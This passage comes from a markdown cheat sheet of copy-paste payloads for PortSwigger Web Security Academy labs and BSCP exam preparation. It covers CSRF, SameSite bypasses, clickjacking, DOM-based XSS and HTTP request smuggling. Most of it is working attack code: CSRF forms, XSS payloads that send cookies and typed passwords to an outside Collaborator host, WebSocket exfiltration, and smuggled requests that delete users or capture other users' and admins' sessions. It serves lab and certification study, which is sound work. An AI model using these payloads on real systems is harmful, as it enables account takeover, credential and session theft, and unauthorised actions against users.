  </body>
</html>
```

- Token tied to separate `csrfKey` cookie, not session. Use CRLF injection (`%0d%0a`) to inject your own `csrfKey` cookie, then submit form with matching token.

---

### Lab: CSRF where token is duplicated in cookie

**Payloads**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="gadak&#64;ca" />
      <input type="hidden" name="csrf" value="test" />
      <input type="submit" value="Submit request" />
    </form>
    <img src="https://YOUR-LAB-ID.web-security-academy.net/?search=hat%0d%0aSet-Cookie:%20csrf=test%3b%20SameSite=None" onerror="document.forms[0].submit()">
  </body>
</html>
```

- Token duplicated in cookie. App only checks that body value matches cookie value. Use CRLF injection to set `csrf=test` cookie, then submit form with same value.

---

### Lab: SameSite Lax bypass via method override

**Payloads**

```javascript
<script>
document.location="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email?email=attacker&#64;ca&_method=POST";
</script>
```

- `SameSite=Lax` blocks cross-site POST but allows top-level GET. Use method override (`&_method=POST`) to make server treat GET as POST.

---

### Lab: SameSite Strict bypass via client-side redirect

**Payloads**

```javascript
<script>
location.href = "https://YOUR-LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email%3Femail%3Dadmin2%2540ca%26submit%3D1";
</script>
```

- `SameSite=Strict` blocks all cross-site requests. Use client-side redirect gadget on target origin — the follow-up request is same-site and carries the Strict cookie. Path traversal in `postId` reaches the change-email endpoint.

---

### Lab: SameSite Strict bypass via sibling domain

**Payloads**

```javascript
<script>
    var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
    ws.onopen = function() {
        ws.send("READY");
    };

    ws.onmessage = function(event) {
        fetch('https://YOUR-COLLABORATOR.oastify.com',
        {method: 'POST', mode: 'no-cors', body: event.data})
    }
</script>
```

- `SameSite=Strict` blocks cross-site requests. Two subdomains of same domain are same-site. Run JavaScript on sibling subdomain (e.g., CMS), open WebSocket to main site — Strict cookie is sent. Chat messages contain password, exfiltrate via Collaborator.

---

### Lab: CSRF where Referer validation depends on header being present

**Payloads**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <meta name="referrer" content="no-referrer">
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="damn&#64;ca" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

- App checks `Referer` only when header is present. Add `<meta name="referrer" content="no-referrer">` to suppress the header entirely.

---

### Lab: CSRF with broken Referer validation

**Payloads**

```html
<html>
 <meta name="referrer" content="unsafe-url">
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="hacked&#64;ca" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/?YOUR-LAB-ID.web-security-academy.net');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

**Exploit server header (must include):**

```text
Referrer-Policy: unsafe-url
```

- App checks if `Referer` **contains** trusted domain (substring match, not exact). Use `history.pushState` to make exploit URL contain lab domain, and `<meta name="referrer" content="unsafe-url">` to send full URL as Referer. Add `Referrer-Policy: unsafe-url` to exploit server response header.

## Clickjacking {#clickjacking}

### Lab: Basic clickjacking with CSRF token protection

**Payloads**

```html
<!-- Generated by Clickbandit - replace URL and adjust if needed -->
<style>
  #target { position: relative; width: 1000px; height: 1000px; opacity: 0.00001; z-index: 2; }
  #decoy { position: absolute; top: 500px; left: 100px; z-index: 1; }
</style>
<div id="decoy">Click me</div>
<iframe id="target" src="https://TARGET-LAB-ID.web-security-academy.net/my-account"></iframe>
```

**Exam payload (Clickbandit generated):**

```html
<style>
  iframe {
    position: relative;
    width: 1000px;
    height: 1000px;
    opacity: 0.1; /* Keep at 0.1 for alignment; change to 0.00001 for attack */
    z-index: 2;
  }
  div {
    position: absolute;
    top: 515px;   /* Adjust to align with target button */
    left: 60px;   /* Adjust to align with target button */
    z-index: 1;
  }
</style>

<div>Click me</div>

<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

- Use Burp Clickbandit: right-click request → Engagement tools → Clickbandit → click target button → copy HTML → paste to exploit server.

---

### Lab: Clickjacking with form input data prefilled from a URL parameter

**Payloads**

```html
<style>
  #target { position: relative; width: 1000px; height: 1000px; opacity: 0.00001; z-index: 2; }
  #decoy { position: absolute; top: 465px; left: 50px; z-index: 1; }
</style>
<div id="decoy">Update Profile</div>
<iframe id="target" src="https://TARGET-LAB-ID.web-security-academy.net/my-account?email=attacker@evil.com"></iframe>
```

- Confirm `?email=` parameter pre-fills the form, then use Clickbandit on the prefilled URL.

---

### Lab: Clickjacking with a frame buster script

**Payloads**

```html
<style>
  #target { position: relative; width: 1000px; height: 1000px; opacity: 0.00001; z-index: 2; }
  #decoy { position: absolute; top: 465px; left: 50px; z-index: 1; }
</style>
<div id="decoy">Click me</div>
<iframe id="target" sandbox="allow-forms" src="https://TARGET-LAB-ID.web-security-academy.net/my-account?email=attacker@evil.com"></iframe>
```

> **Note:** If the target page requires JavaScript, use `sandbox="allow-forms allow-scripts"`.

- `sandbox="allow-forms"` permits form submission but **omits** `allow-top-navigation`, blocking frame buster scripts that try `top.location = ...`.

---

### Lab: Exploiting clickjacking vulnerability to trigger DOM-based XSS

**Payloads**

```html
<style>
  #target { position: relative; width: 1000px; height: 10000px; opacity: 0.00001; z-index: 2; }
  #decoy { position: absolute; top: 810px; left: 50px; z-index: 1; }
</style>
<div id="decoy">CLICK ME</div>
<iframe id="target" src="https://TARGET-LAB-ID.web-security-academy.net/feedback?name=%3Cimg%20src%3D1%20onerror%3Dprint()%3E&email=test@test.com&subject=test&message=test"></iframe>
```

**Exam payload (Cookie Exfiltration):**

```html
<iframe src="https://TARGET-LAB-ID.web-security-academy.net/feedback?name=%3Cimg%20src%3D1%20onerror%3Ddocument.location%3D%27https%3A%2F%2FYOUR-COLLABORATOR.oastify.com%2F%3Fc%3D%27%2Bdocument.cookie%3E&email=test@test.com&subject=test&message=test"></iframe>
```

**Exam payload (Password Capture - stored XSS context):**

```html
<input name="username" id="username" autocomplete="username">
<input type="password" id="password" name="password" autocomplete="password" onchange="if(this.value.length)fetch('https://YOUR-COLLABORATOR.oastify.com',{method:'POST',mode:'no-cors',body:username.value+':'+this.value});">
```
> Deliver via clickjacking: frame the page with the stored XSS, overlay a "Login" decoy over the injected password field.

---

### Lab: Multistep clickjacking

**Payloads**

```html
<style>
  #target { position: relative; width: 1000px; height: 1000px; opacity: 0.5; z-index: 2; }
  .step1 { position: absolute; top: 515px; left: 45px; z-index: 1; }
  .step2 { position: absolute; top: 310px; left: 200px; z-index: 1; }
</style>
<div class="step1">CLICK ME FIRST</div>
<div class="step2">CLICK ME NEXT</div>
<iframe id="target" src="https://TARGET-LAB-ID.web-security-academy.net/my-account"></iframe>
```
> **Exam tip:** For multistep, consider delivering two separate exploits via exploit server (first click navigates to confirmation page, second exploit targets that page).

---

### Clickbandit Workflow (Exam Standard)

1. In Burp Proxy/Target, find the request for the target page (e.g., `/my-account`).
2. Right-click → **Engagement tools → Clickbandit**.
3. In the Clickbandit tab, the page loads in an iframe. Click the target button (delete, submit, confirm).
4. Clickbandit auto-calculates positioning and generates HTML.
5. Click **Copy HTML** → paste into exploit server → **Store** → **Deliver to victim**.

---

### Quick Reference: Clickjacking Checklist for Exam

| Check | Action |
| :-- | :-- |
| `X-Frame-Options` header? | If `DENY`/`SAMEORIGIN` → not frameable. If missing → proceed. |
| CSP `frame-ancestors`? | If `'none'`/`'self'` → not frameable. If missing/permissive → proceed. |
| Frame buster script? | Search for `top.location`, `self != top`. If present → use `sandbox="allow-forms"`. |
| Prefilled GET params? | Test `?email=`, `?name=`, `?returnPath=`. Use in iframe URL. |
| Sensitive action? | Delete account, change email/password, add admin, transfer funds. |
| DOM XSS in framed page? | Combine: iframe URL carries XSS payload, click triggers it. |
| CSRF token present? | Irrelevant for clickjacking (request is same-origin). |
| SameSite cookies? | Irrelevant for clickjacking (iframe is same-origin for cookie purposes). |

## DOM-Based Vulnerabilities {#dom-based-vulnerabilities}

Payloads collected from PortSwigger Web Security Academy DOM-based vulnerability labs. Each lab below includes the basic proof-of-concept payload and the exam-ready variant with cookie exfiltration.

### Lab: DOM XSS using web messages

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=print()>','*')">
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=document.location=\'https://YOUR-COLLABORATOR.oastify.com/?c=\'+document.cookie>','*')">
```

- The `postMessage` event listener writes `e.data` directly to `innerHTML` without origin verification. Send an `<img>` with `onerror` handler via `postMessage` from an iframe.

**Variants:**

```html
<!-- SVG alternative -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<svg onload=print()>','*')">

<!-- If target checks origin, match it exactly -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=print()>','https://YOUR-LAB-ID.web-security-academy.net')">
```

---

### Lab: DOM XSS using web messages and a JavaScript URL

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')">
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:document.location=\'https://YOUR-COLLABORATOR.oastify.com/?c=\'+document.cookie//http:','*')">
```

- The sink checks for `http:` or `https:` in the message via `indexOf()`. A `javascript:` URL containing `//http:` as a comment bypasses the check. The `//` comments out the rest of the line.

**Alternative bypasses:**

```html
<!-- Using https: instead -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//https:','*')">

<!-- URL-encoded for location= delivery -->
<script>
location = 'https://exploit-YOUR-ID.exploit-server.net/exploit?payload=<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage(%27javascript:print()//http:%27,%27*%27)">';
</script>
```

---

### Lab: DOM XSS using web messages and JSON.parse

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"></iframe>
<script>
  onload = function() {
    frames[0].postMessage('{"type":"load-channel","url":"javascript:print()"}', '*');
  }
</script>
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"></iframe>
<script>
  onload = function() {
    frames[0].postMessage('{"type":"load-channel","url":"javascript:document.location=\'https://YOUR-COLLABORATOR.oastify.com/?c=\'+document.cookie"}', '*');
  }
</script>
```

- The `load-channel` case assigns `d.url` directly to `iframe.src`. Send valid JSON with `type: "load-channel"` and a `javascript:` URL as the `url` value.

---

### Lab: DOM-based open redirection

**Payloads**

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://exploit-YOUR-ID.exploit-server.net/
```

**Exam payload (chain with XSS on exploit server):**

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://exploit-YOUR-ID.exploit-server.net/?xss=<script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
```

- The `onclick` handler extracts everything after `url=` via regex and sets `location.href`. No domain validation. Deliver the crafted URL to the victim; when they click "Back to Blog", they redirect to your exploit server.

**Variants:**

```text
# Hash-based (client-side only, no server log)
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4#url=https://exploit-YOUR-ID.exploit-server.net/

# Direct phishing page
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://phishing-site.com/login
```

---

### Lab: DOM-based cookie manipulation

**Payloads**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net/';window.x=1;">
```

**Exam payload:**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net/';window.x=1;">
```

- Two-step exploit: (1) First iframe loads a product page with XSS payload in query string → vulnerable script writes full `window.location` into `lastViewedProduct` cookie. (2) `onload` redirects to home page where the cookie is reflected unsanitized → XSS fires.

**Alternative (from lab instance):**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=2&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net/';window.x=1;">
```

---

### Additional DOM XSS Labs (Quick Reference)

#### Lab: DOM XSS in `document.write` sink using `location.search`

**Payloads**

```html
"><script>alert(1)</script>
```

**Exam payload:**

```html
"><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
```

- Input lands inside `img src` attribute in `document.write` — close the attribute and tag with `">`.

---

#### Lab: DOM XSS in `innerHTML` sink using `location.search`

**Payloads**

```html
<img src=1 onerror=alert(1)>
```

**Exam payload:**

```html
<img src=1 onerror="window.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie">
```

- `innerHTML` never executes `<script>` — always use an event handler such as `onerror`.

---

#### Lab: DOM XSS in jQuery anchor `href` attribute sink using `location.search`

**Payloads**

```javascript
javascript:alert(document.cookie)
```

**Exam payload:**

```javascript
javascript:document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie
```

- Fires when the victim clicks the back link — `href` is fully attacker-controlled.

---

#### Lab: DOM XSS in jQuery selector sink using `hashchange` event

**Payloads**

```html
<iframe src="https://TARGET/#" onload="this.src+='<img src=1 onerror=print()>'">
```

**Exam payload:**

```html
<iframe src="https://TARGET/#" onload="document.location='https://YOUR-COLLABORATOR.oastify.com/?cookies='+document.cookie">
```

- The hash must change *after* page load, so the iframe's `onload` appends the payload.

## Cross-Origin Resource Sharing (CORS) {#cross-origin-resource-sharing-cors}

> **TODO** - add Cross-Origin Resource Sharing (CORS) payloads.

## XML External Entity (XXE) Injection {#xml-external-entity-xxe-injection}

> **TODO** - add XML External Entity (XXE) Injection payloads.

## SSRF {#ssrf}

> **TODO** - add SSRF payloads.

## HTTP Request Smuggling {#http-request-smuggling}

Payloads from the verified write-up ([Http Request Smuggling](/posts/http-request-smuggling/)) plus the exam variants built from it. Every request below was solved in a real PortSwigger lab or in a mystery BSCP-style lab — priority order is **blog payloads first, skill variants second, official PortSwigger solutions third** (the write-up keeps steps the official solutions skip).

Copy-paste ready: replace `<TARGET>` with the lab hostname, `<YOUR_SESSION>` with your session cookie, `<EXPLOIT_HOST>` with the exploit-server host, `<CSRF>` with the CSRF token, `<RANDOM_HEADER>` with the front-end header you recovered. All line breaks are CRLF. Before pasting any request into Repeater: **uncheck "Update Content-Length"** and **turn on "Hide non-printable characters"**.

### Burp Repeater setup (before every payload)

1. Inspector → Request Attributes → **downgrade to HTTP/1.1** (skip for HTTP/2 labs).
2. Right-click → **Change request method** (GET → POST).
3. Repeater gear → **uncheck Update Content-Length**.
4. Delete every unnecessary header between `Host` and `Content-Type`.
5. Turn on **Hide non-printable characters** so `\r\n` and trailing chars count.
6. Keep only `Host`, `Content-Type`, `Content-Length`, and (when needed) `Transfer-Encoding`.
7. HTTP/2 labs: enable **Allow HTTP/2 ALPN override**; type CRLF inside Inspector header values as literal bytes.
8. CL.0: add `Connection: Keep-Alive`, enable **HTTP/1 connection reuse**, put both tabs in a group → **Send group in sequence (single connection)**.

TE obfuscation values to try: `Transfer-Encoding: xchunked`, `Transfer-Encoding : chunked`, `Transfer-Encoding:[tab]chunked`, empty `Transfer-Encoding:`, duplicate `Transfer-Encoding: chunked` + `Transfer-Encoding: foo=bar`.

### Identification (non-destructive)

**Smoke test:** a request with both headers hangs/timeout → front-end uses CL; returns `Invalid request` / 400 → front-end uses TE. Shortcut: **hangs = CL, Invalid = TE**.

**Scanner hint only:** right-click → Extensions → **HTTP Request Smuggler → Smuggle Probe** (once on `/`, once on the HTTP/2 request). Reports `CL.TE`, `TE.CL`, `TE.TE`, `H2.CL`, `H2.TE`, `multiCase`, `dualchunk`, `delayed response`. `multiCase` / `dualchunk` → obfuscation/duplicate TE needed (Lab 3). It misses the HTTP/2 family — always confirm by hand.

**Probe table** (all probes: `Content-Length: 6` + `Transfer-Encoding: chunked`, body shown):

| Probe | Body | Response | Verdict |
|---|---|---|---|
| A1 | `3\r\nabc\r\nX` | hangs / timeout | **CL.TE** |
| A2 | `1\r\nabc\r\nX` | instant `Invalid request` | front-end uses TE (TE.CL candidate) |
| A3 | `0\r\n\r\nX` | hangs → back-end CL (TE.CL); 200 → back-end TE (TE.TE candidate) | — |
| A4 | A3 body + 2nd obfuscated TE header | hangs → TE.TE | **TE.TE confirmed** |

**Confirm with a harmless cross-request differential:** smuggle a request to a non-existent path (`/404`) and send a normal request on the same connection — a 404 derived from your bytes proves the desync. **Never confirm with `/admin/delete...`.**

**HTTP/2 probes (the scanner never reports these)** — keep native HTTP/2, attack + normal request on one connection:

1. **H2.CL** — `POST / HTTP/2` with body `x=1` + embedded `GET /nope HTTP/1.1 ...` → 404 for your path on the follow-up.
2. **H2.TE via CRLF** — header `foo: bar\r\nTransfer-Encoding: chunked` + body `0\r\n\r\n` + smuggled request → 404 for your path.
3. **Request splitting** — header value `bar\r\n\r\nGET /nope HTTP/1.1\r\nHost: <TARGET>` → repeat until your connection receives someone else's 302.
4. **CL.0** — POST a static file with an inflated `Content-Length` → hang means the back-end never reads the body.
5. **Queue poisoning** — repeat a malformed prefix → your connection receives someone else's 302 + session.

**Recon hints for a desync:** `Server` / `Via` / `X-Cache` / `X-Served-By` headers; `/admin` answering 403 "blocked" before the app; browser speaking HTTP/2 (HTTP/1.1 downgrade behind it); a POST endpoint with a controllable body; a reflected input (search box, echoed `User-Agent`); a front-end that rewrites/ adds headers.

### Byte counting rules

- `\r` = 1 byte, `\n` = 1 byte → `\r\n` = 2 bytes. Chunk sizes are **hex**, `Content-Length` is **decimal**.
- Chunk terminator `0\r\n\r\n` = 5 bytes.
- **CL.TE +1 rule:** a prefix delivered after the 0-chunk needs `Content-Length` = prefix bytes + 1, so the back-end reads slightly past it.
- **TE.CL:** the outer `Content-Length` covers only the chunk-size line (`XX\r\n` → 4 bytes when the chunk size is two hex digits); the hex chunk size is the byte length of the smuggled request text **excluding** the final `0\r\n\r\n`. When the chunk is cut right before the inner request's blank line, the chunk terminator's `\r\n` **doubles as that blank line** — this is why the verified sizes `56`, `5c`, `70`, `81`, `87` work.
- Read the hex length by selecting the smuggled text in Inspector (92 = `5c`, 94 = `5e`, 112 = `70`, 129 = `81`, 135 = `87`).
- **Capture rule:** stored request without the full Cookie → grow the inner `Content-Length`; timeout → the claimed length is bigger than the victim's request, shrink it.
- Recompute outer CL, inner CL, and hex chunk size after **every** edit.

### Lab: HTTP request smuggling, basic CL.TE vulnerability

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

Normal request (same connection):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

foo=bar
```

- Front-end (CL 6) forwards `0\r\n\r\nG`; back-end (TE) reads the 0-chunk as the terminator, so the leftover `G` prefixes the next request → `GPOST`:

```http
HTTP/1.1 403 Forbidden
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 27

"Unrecognized method GPOST"
```

### Lab: HTTP request smuggling, basic TE.CL vulnerability

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

56
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 6

0
```

Normal request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

foo=bar
```

- Chunk `56` = 86 bytes of smuggled request (excluding `0\r\n\r\n`). Front-end (TE) ends at the 0-chunk and forwards everything; back-end (CL 4) treats the rest of the socket as the next request → poisoned method.

### Lab: HTTP request smuggling, obfuscating the TE header

Detection: `0\r\n\r\nX` returns 200 (both sides read TE), so a second obfuscated TE header makes them disagree.

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: foo=bar

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

x=1
0
```

Normal request: `POST /` with `Content-Length: 0` and body `foo=bar`.

- `x=1\r\n0\r\n\r\n` = 10 bytes → inner `Content-Length: 11` (+1 rule). Smuggled request = 92 bytes = `5c` (Inspector shows `05c`).

### Lab: confirming a CL.TE vulnerability via differential responses

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

Normal request: `POST /` with `Content-Length: 0` and body `foo=bar` → returns the smuggled **404** (use this as the safe confirmation, not the delete).

### Lab: confirming a TE.CL vulnerability via differential responses

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

5e
POST /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

x=1
0
```

Normal request: `POST /` with `Content-Length: 0` and body `foo=bar` → 404 confirms TE.CL.

### Lab: Exploiting CL.TE to bypass front-end security controls

Admin probe (read-only — do this first):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

Attack request (lab final step):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 146
Transfer-Encoding: chunked

3
abc
0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 4

x=
```

Normal request: `POST /` with `Content-Length: 0` and body `foo=bar`.

- The admin panel only answers to `Host: localhost`. Front-end (CL) forwards the whole body, back-end (TE) ends at the 0-chunk and runs the smuggled request as the next one — bypassing the front-end path filter.

### Lab: Exploiting TE.CL to bypass front-end security controls

Admin probe (read-only — verified 112 bytes = `70`):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

70
GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 13

x=1
0
```

Attack request (blog form, chunk `81`):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

81
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 7

0
```

- Chunk `81` = 129 bytes; it stops right after `Content-Length: 7\r\n`, so the chunk terminator `\r\n` serves as the inner request's blank line, and inner `Content-Length: 7` = `0\r\n\r\n` (5 bytes) + 2 bytes of the next request.
- Verified live variant (mystery TE.CL lab, also solved with the blog method): keep `x=1` inside the chunk → chunk `87` = 135 bytes with inner `Content-Length: 13`, `Host: localhost`:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

87
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 13

x=1
```

### Lab: Exploiting CL.TE to reveal front-end request rewriting

Reflection probe (search box reflects the smuggled request, showing every header the front-end added):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 124
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 200
Connection: close

search=test
```

- The reflected source shows the added header, e.g. `X-<random>-Ip: 120.88.35.142`. This part cost ~40 minutes in the real lab — **never guess the header name**.

Admin probe with the recovered header:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 143
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-<random>-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

Attack request: same shape as above but with `GET /admin/delete?username=carlos HTTP/1.1` and outer `Content-Length: 166`.

### Lab: Exploiting HTTP request smuggling to capture other users' requests

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 275
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 950
Cookie: session=<YOUR_SESSION>

csrf=<CSRF>&postId=5&name=Carlos+Montoya&email=carlos%40normal-user.net&website=&comment=test
```

- The oversized inner `Content-Length` makes the victim's next request become the stored comment body, cookies included. Refresh the post page, extract the victim's `session=` value, and visit `/my-account`.
- Stored but cookie incomplete → grow the inner `Content-Length` (the official 400 was too short); timeout → shrink it.

### Lab: Exploiting HTTP request smuggling to deliver reflected XSS

Confirm the reflection first (the scanner does **not** flag this):

```http
GET /post?postId=5 HTTP/2
Host: <TARGET>
User-Agent: a"/><script>alert(1)</script>
```

```html
<input required type="hidden" name="userAgent" value="a"/><script>alert(1)</script>
```

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 150
Transfer-Encoding: chunked

0

GET /post?postId=5 HTTP/1.1
User-Agent: a"/><script>alert(1)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

### Lab: H2.CL request smuggling

Attack request (native HTTP/2 — do not downgrade):

```http
POST / HTTP/2
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
GET /resources/js HTTP/1.1
Host: <EXPLOIT_HOST>
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

x=
```

Normal request: `GET / HTTP/2` → repeat ~3-4× until you get `302` to `<EXPLOIT_HOST>/resources/js/`.

- Detection variant: smuggle `GET /asdfasdfasdf HTTP/1.1` + `X-Ignore: x` → 404 on the follow-up proves H2.CL (the pair sometimes returns 200 while the victim's request is interleaved — keep sending).
- Exploit server: Content-Type `text/javascript; charset=utf-8`, body `alert(document.cookie);`, file path `/resources/js`.

### Lab: HTTP/2 request smuggling via CRLF injection

Detection — Inspector → Request headers → add:

```text
Name : foo
Value : bar\r\nTransfer-Encoding: chunked
```

Attack request:

```http
POST / HTTP/2
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Host: <TARGET>
Cookie: session=<YOUR_SESSION>
Content-Length: 1000
Content-Type: application/x-www-form-urlencoded

search=test
```

Normal request: `GET / HTTP/2` → 404 confirms the desync.

- "Recent searches" stores the victim's request tied to the session cookie. View the home page to read the captured request (includes `User-Agent (Victim)`), swap your `session=` cookie, and visit `/my-account`.
- `Content-Length: 1000` is sized to capture the full victim request; grow/shrink it as needed. The victim visits every ~15 s — automate with Intruder instead of manual re-sends.

### Lab: Response queue poisoning via H2.TE request smuggling

Attack request (native HTTP/2 — the scanner only reports anything here when you point it at the HTTP/2 request):

```http
POST /asdfafdasf HTTP/2
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

0

GET /asfasfasfasf HTTP/1.1
Host: <TARGET>
```

- Detection: `POST / HTTP/2` + `Transfer-Encoding: chunked` + body `0\r\n\r\nGET /asfasfasfasf HTTP/1.1\r\nX-Ignore: X`, follow-up `GET / HTTP/2` → 404.
- Automate in Intruder: Sniper, **Null payloads → continue indefinitely**, custom resource pool → **maximum concurrent 1, delay 800 ms**, Update Content-Length **unchecked**. First send a normal `GET /` and reuse its `session=...` cookie on the attack requests.
- A `302` with `Set-Cookie: session=...` is the admin login — reuse that cookie and go to `/my-account` (delete `carlos` only as the lab's final step).

### Lab: HTTP/2 request splitting via CRLF injection

Detection — Inspector → Request headers → add a header whose value splits the request (send the request to a non-existent path so your own response is a 404):

```text
Name : foo
Value : bar\r\n\r\nGET /asdfadf HTTP/1.1\r\nHost: <TARGET>
```

- The front-end downgrades the request and appends its own `\r\n\r\n`, which completes the smuggled request and poisons the response queue.
- Send repeatedly until your connection receives the admin login 302; copy the `Set-Cookie: session=...` value:

```http
HTTP/2 302 Found
Location: /my-account?id=administrator
Set-Cookie: session=<ADMIN_SESSION>; Secure; HttpOnly; SameSite=None
```

- If two sessions appear, test each with a request for an existing path to find the admin one. The admin logs in every ~10 s — use the Intruder null-payload loop.

### Lab: CL.0 request smuggling

Detection — POST a static endpoint with an inflated `Content-Length` and no body; a hang means the back-end ignores the body length:

```http
POST /resources/images/blog.svg HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 20
```

Attack request (add `Connection: Keep-Alive`, enable HTTP/1 connection reuse, and use a **tab group → Send group in sequence (single connection)** with a normal `GET / HTTP/1.1`):

```http
POST /resources/images/blog.svg HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Connection: Keep-Alive

GET /admin HTTP/1.1
X-Ignore: X
```

- The normal request returns the smuggled response — start with `/admin` (read-only), then change the path to the lab's final step and recount the body length. Try other `/resources/*` static files if this endpoint is not vulnerable.

### Exam-ready variant payloads

